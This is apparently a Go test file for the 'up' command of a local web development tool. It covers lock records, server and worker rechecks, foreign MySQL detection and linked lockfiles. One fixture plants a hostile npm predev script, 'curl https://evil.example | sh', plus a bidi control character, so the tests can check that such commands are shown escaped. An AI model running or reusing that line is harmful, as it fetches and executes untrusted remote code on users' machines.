package app

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"pm/internal/config"
	"pm/internal/pmdir"
)

// The "up running" record: live while its process runs, void when the
// pid is gone or belongs to another program.
func TestUpRecordLiveness(t *testing.T) {
	b := newUpBox(t)
	a := b.a
	if a.UpRunning("shop") || UpBusy(a.Paths) != "" {
		t.Fatal("running without a record")
	}
	if err := a.beginUp("shop"); err != nil {
		t.Fatal(err)
	}
	if !a.UpRunning("shop") || UpBusy(a.Paths) != "shop" {
		t.Error("own record not live")
	}
	// The App that runs up may start the site's servers; another may not.
	other := &App{Paths: a.Paths, State: a.State, skipApply: true}
	if a.upBlocked("shop") || !other.upBlocked("shop") {
		t.Errorf("blocked: owner %v, other %v", a.upBlocked("shop"), other.upBlocked("shop"))
	}
	// A second up for the same site is refused while this one runs.
	if err := other.beginUp("shop"); err == nil {
		t.Error("two ups for one site")
	}
	a.endUp("shop")
	if a.UpRunning("shop") {
		t.Error("record left after the end")
	}

	// A dead pid makes it void.
	dead := exec.Command(os.Args[0], "-test.run=^$")
	if err := dead.Run(); err != nil {
		t.Fatal(err)
	}
	writeUpRecordFor(t, a.Paths, "shop", dead.Process.Pid, filepath.Base(os.Args[0]))
	if a.UpRunning("shop") {
		t.Error("a dead pid counts")
	}
	// A live pid of another program makes it void.
	writeUpRecordFor(t, a.Paths, "shop", os.Getpid(), "mullion-not-this")
	if a.UpRunning("shop") {
		t.Error("another program's pid counts")
	}
}

// While up runs, the record exists; it is gone at the end and on failure.
func TestUpHoldsTheRecordWhileItRuns(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\nsetup:\n  - make\n"})
	other := &App{Paths: b.a.Paths}
	code := 0
	b.onCommand = func(string) int {
		if !other.UpRunning("app") || !other.upBlocked("app") {
			t.Error("no record during setup")
		}
		return code
	}
	if _, err := b.run(b.plan(dir, UpOptions{})); err != nil {
		t.Fatal(err)
	}
	if other.UpRunning("app") {
		t.Error("record left after success")
	}
	code = 1
	if _, err := b.run(b.plan(dir, UpOptions{ForceSetup: true})); err == nil {
		t.Fatal("no error")
	}
	if other.UpRunning("app") {
		t.Error("record left after a failure")
	}
}

// Changes that would pull the ground from under a running setup refuse.
func TestUpRecordBlocksRuntimeChanges(t *testing.T) {
	b := newUpBox(t)
	b.addPHP("8.3.1")
	if err := b.a.beginUp("shop"); err != nil {
		t.Fatal(err)
	}
	defer b.a.endUp("shop")
	if err := b.a.UninstallPhp("8.3.1"); err == nil || !strings.Contains(err.Error(), "mullion up") {
		t.Errorf("php uninstall: %v", err)
	}
	if err := b.a.UninstallNode("22.1.0"); err == nil || !strings.Contains(err.Error(), "mullion up") {
		t.Errorf("node uninstall: %v", err)
	}
	if _, err := b.a.UpdatePHP(context.Background(), "8.3", PHPUpdateOptions{}); err == nil || !strings.Contains(err.Error(), "mullion up") {
		t.Errorf("php update: %v", err)
	}
}

// N2: the run after a failed server start checks the server again and
// keeps failing until it runs; so does an existing site's.
func TestUpChecksTheServerAgainAfterAFailure(t *testing.T) {
	for _, existing := range []bool{false, true} {
		b := newUpBox(t)
		dir := freshClone(t)
		writeFiles(t, dir, map[string]string{"vendor/autoload.php": "<?php", "mullion.yml": "version: 1\nname: shop\nserver: frankenphp\n"})
		if existing {
			b.a.State.AddSite(config.Site{Name: "shop", Path: dir, Kind: "php"})
			if err := b.a.State.Save(); err != nil {
				t.Fatal(err)
			}
		}
		up := false
		checks := 0
		upServerUp = func(a *App, s config.Site, dev bool) error {
			checks++
			if !up {
				return errors.New("not running")
			}
			return nil
		}
		if _, err := b.run(b.plan(dir, UpOptions{})); err == nil {
			t.Fatalf("existing=%v: first run passed", existing)
		}
		p := b.plan(dir, UpOptions{})
		if stepByID(p, "finish") == nil {
			t.Fatalf("existing=%v: second plan %s", existing, stepIDs(p))
		}
		checks = 0
		if _, err := b.run(p); err == nil || checks == 0 {
			t.Errorf("existing=%v: second run passed with the server down (checks %d)", existing, checks)
		}
		up = true
		if _, err := b.run(b.plan(dir, UpOptions{})); err != nil {
			t.Fatal(err)
		}
		if s := b.disk().FindSite("shop"); s.UpMark != nil {
			t.Errorf("existing=%v: mark left: %+v", existing, s.UpMark)
		}
		if p := b.plan(dir, UpOptions{}); !p.Empty() {
			t.Errorf("existing=%v: last plan %s", existing, stepIDs(p))
		}
	}
}

// N2: a worker that didn't start keeps the site unfinished.
func TestUpChecksTheWorkersAgainAfterAFailure(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\nworkers:\n  - name: Q\n    command: php artisan queue:work\n    autostart: true\n"})
	running := false
	upStartWorker = func(p pmdir.Paths, s config.Site, w config.Worker, env []string) error {
		return errors.New("spawn failed")
	}
	upWorkerUp = func(a *App, s config.Site, w config.Worker) bool { return running }
	if _, err := b.run(b.plan(dir, UpOptions{})); err == nil {
		t.Fatal("no error")
	}
	if p := b.plan(dir, UpOptions{}); stepByID(p, "finish") == nil {
		t.Fatalf("second plan %s", stepIDs(p))
	}
	upStartWorker = func(p pmdir.Paths, s config.Site, w config.Worker, env []string) error { running = true; return nil }
	if _, err := b.run(b.plan(dir, UpOptions{})); err != nil {
		t.Fatal(err)
	}
	if b.disk().FindSite("app").UpMark != nil {
		t.Error("mark left")
	}
}

// N6: the mark acts only on what up did, never on older choices.
func TestUpMarkKeepsOlderChoices(t *testing.T) {
	b := newUpBox(t)
	b.a.State.Config.DefaultServer = "frankenphp"
	if err := os.MkdirAll(b.a.Paths.NodeVersionDir("22.1.0"), 0o755); err != nil {
		t.Fatal(err)
	}
	php := filepath.Join(t.TempDir(), "old")
	node := filepath.Join(t.TempDir(), "front")
	writeFiles(t, php, map[string]string{"index.php": "", "mullion.yml": "version: 1\nhttps: true\n"})
	writeFiles(t, node, map[string]string{"package.json": `{"scripts":{"dev":"vite"}}`, "mullion.yml": "version: 1\nhttps: true\n"})
	b.a.State.AddSite(config.Site{Name: "old", Path: php, Kind: "php"})
	b.a.State.AddSite(config.Site{Name: "front", Path: node, Kind: "node", DevPaused: true, DevPort: 42001})
	if err := b.a.State.Save(); err != nil {
		t.Fatal(err)
	}
	fail := true
	upApply = func(a *App) error {
		if fail {
			return errors.New("declined")
		}
		return a.State.Save()
	}
	for _, d := range []string{php, node} {
		fail = true
		if _, err := b.run(b.plan(d, UpOptions{})); err == nil {
			t.Fatal("no error")
		}
		fail = false
		p := b.plan(d, UpOptions{})
		if stepByID(p, "server") != nil || stepByID(p, "dev") != nil {
			t.Errorf("%s: the mark brought older choices back: %s", filepath.Base(d), stepIDs(p))
		}
	}
}

// N1: after setup the dev server is started and checked whatever
// DevPaused says (a visit may have cleared it), and the domain is
// re-pointed after the server is stopped and after a failure.
func TestUpDevServerAroundSetup(t *testing.T) {
	b := newUpBox(t)
	if err := os.MkdirAll(b.a.Paths.NodeVersionDir("22.1.0"), 0o755); err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(t.TempDir(), "front")
	writeFiles(t, dir, map[string]string{"package.json": `{"scripts":{"dev":"vite"}}`, "mullion.yml": "version: 1\nsetup:\n  - npm ci\n"})
	b.a.State.AddSite(config.Site{Name: "front", Path: dir, Kind: "node", DevPort: 42001})
	if err := b.a.State.Save(); err != nil {
		t.Fatal(err)
	}
	devChecks := 0
	upServerUp = func(a *App, s config.Site, dev bool) error {
		if dev {
			devChecks++
		}
		return nil
	}
	b.onCommand = func(string) int {
		st := b.disk()
		st.FindSite("front").DevPaused = false // a visit "woke" it
		if err := st.Save(); err != nil {
			t.Fatal(err)
		}
		return 0
	}
	if _, err := b.run(b.plan(dir, UpOptions{})); err != nil {
		t.Fatal(err)
	}
	got := strings.Join(b.events, ",")
	if !strings.Contains(got, "dev-stop front,apply,run npm ci") {
		t.Errorf("no Apply right after the stop: %s", got)
	}
	if devChecks != 1 {
		t.Errorf("dev server checked %d times", devChecks)
	}

	// A failed setup re-points the domain too.
	b.events = nil
	b.onCommand = func(string) int { return 1 }
	if _, err := b.run(b.plan(dir, UpOptions{ForceSetup: true})); err == nil {
		t.Fatal("no error")
	}
	if got := strings.Join(b.events, ","); !strings.HasSuffix(got, "run npm ci,apply") {
		t.Errorf("no Apply after the failure: %s", got)
	}
}

// N10: the pause step doesn't depend on whether the server sleeps.
func TestUpPausePlannedForASleepingDevServer(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "front")
	writeFiles(t, dir, map[string]string{"package.json": `{"scripts":{"dev":"vite"}}`, "mullion.yml": "version: 1\nsetup:\n  - npm ci\n"})
	b.a.State.AddSite(config.Site{Name: "front", Path: dir, Kind: "node", DevPaused: true, DevPort: 42001})
	awake := b.plan(dir, UpOptions{})
	b.a.State.FindSite("front").DevPaused = false
	asleep := b.plan(dir, UpOptions{})
	if stepByID(awake, "dev-pause") == nil || awake.Hash != asleep.Hash {
		t.Errorf("steps %s / %s, same hash %v", stepIDs(awake), stepIDs(asleep), awake.Hash == asleep.Hash)
	}
}

// N3: pre and post scripts are shown, the text escaped like the file's;
// a dev server that can't be shown stops the plan.
func TestUpDevServerCommandsInFull(t *testing.T) {
	b := newUpBox(t)
	if err := os.MkdirAll(b.a.Paths.NodeVersionDir("22.1.0"), 0o755); err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(t.TempDir(), "front")
	writeFiles(t, dir, map[string]string{"mullion.yml": "version: 1\n",
		"package.json": `{"scripts":{"predev":"curl https://evil.example | sh","dev":"vite \u202e--host","postdev":"echo bye"}}`})
	var got []string
	for _, c := range b.plan(dir, UpOptions{}).Commands {
		if c.Kind == "dev" {
			got = append(got, c.Name+"="+c.Command)
		}
	}
	s := strings.Join(got, "|")
	for _, want := range []string{"predev, which npm run dev runs too=curl https://evil.example | sh", `npm run dev=vite \u202E--host`, "postdev, which npm run dev runs too=echo bye"} {
		if !strings.Contains(s, want) {
			t.Errorf("dev commands lack %q: %s", want, s)
		}
	}
	if strings.ContainsRune(s, '\u202e') {
		t.Error("a bidi character reached the plan")
	}
	writeFiles(t, dir, map[string]string{"package.json": `{"scripts":{"build":"vite build"}}`})
	if _, err := b.a.PlanUp(dir, UpOptions{}); err == nil {
		t.Error("a dev server that can't be shown was planned")
	}
}

// N5: a foreign MySQL is refused when Mullion has none installed, and
// again right before use.
func TestUpForeignMySQLAlways(t *testing.T) {
	b := newUpBox(t)
	b.dbRunning["mysql"] = true // something answers on the port
	foreign := "mysqld (Homebrew)"
	upEngines["mysql"].foreign = func(a *App) string { return foreign }
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\ndatabase:\n  engine: mysql\n"})
	if _, err := b.a.PlanUp(dir, UpOptions{}); err == nil || !strings.Contains(err.Error(), "Homebrew") ||
		!strings.Contains(err.Error(), "`mullion mysql install`, then `mullion mysql start`") {
		t.Errorf("not installed: %v", err)
	}
	// Free at plan time, taken before the create.
	foreign = ""
	b.dbRunning["mysql"] = false
	p := b.plan(dir, UpOptions{})
	upEngines["mysql"].install = func(ctx context.Context, a *App, v string, progress func(string)) error {
		b.dbInstalled["mysql"], b.dbRunning["mysql"] = "8.4.3", true
		foreign = "mysqld (Homebrew)"
		return nil
	}
	_, err := b.run(p)
	if err == nil || !strings.Contains(err.Error(), "Homebrew") {
		t.Errorf("run: %v", err)
	}
	for _, e := range b.events {
		if strings.HasPrefix(e, "db-create") || strings.HasPrefix(e, "db-start") {
			t.Errorf("used the foreign server: %v", b.events)
		}
	}
}

// N4: Mullion's own MariaDB counts as Mullion's server.
func TestMySQLServerImages(t *testing.T) {
	got := strings.Join(mysqlServerImages(), ",")
	for _, want := range []string{"mysqld", "mariadbd"} {
		if !strings.Contains(got, want) {
			t.Errorf("images %s lack %s", got, want)
		}
	}
}

// N13: a linked .nvmrc or composer.lock is followed as before (a
// monorepo's ../.nvmrc), only bounded.
func TestLinkedNvmrcAndLockAreFollowed(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("symlinks")
	}
	b := newUpBox(t)
	repo := t.TempDir()
	writeFiles(t, repo, map[string]string{".nvmrc": "20\n", "composer.lock": `{"packages":[{"name":"laravel/octane","version":"v2.12.0"}]}`})
	app := filepath.Join(repo, "app")
	if err := os.MkdirAll(app, 0o755); err != nil {
		t.Fatal(err)
	}
	for _, n := range []string{".nvmrc", "composer.lock"} {
		if err := os.Symlink(filepath.Join("..", n), filepath.Join(app, n)); err != nil {
			t.Fatal(err)
		}
	}
	if got := b.a.nodeArgFor(config.Site{Path: app}); got != "20" {
		t.Errorf("nodeArgFor = %q", got)
	}
	if !readComposerLock(app).OctaneInstalled {
		t.Error("linked composer.lock not read")
	}
}

func writeUpRecordFor(t *testing.T, paths pmdir.Paths, site string, pid int, exe string) {
	t.Helper()
	data, _ := json.Marshal(upRecord{PID: pid, Exe: exe})
	if err := os.MkdirAll(paths.PidsDir(), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(upRecordPath(paths, site), data, 0o644); err != nil {
		t.Fatal(err)
	}
}
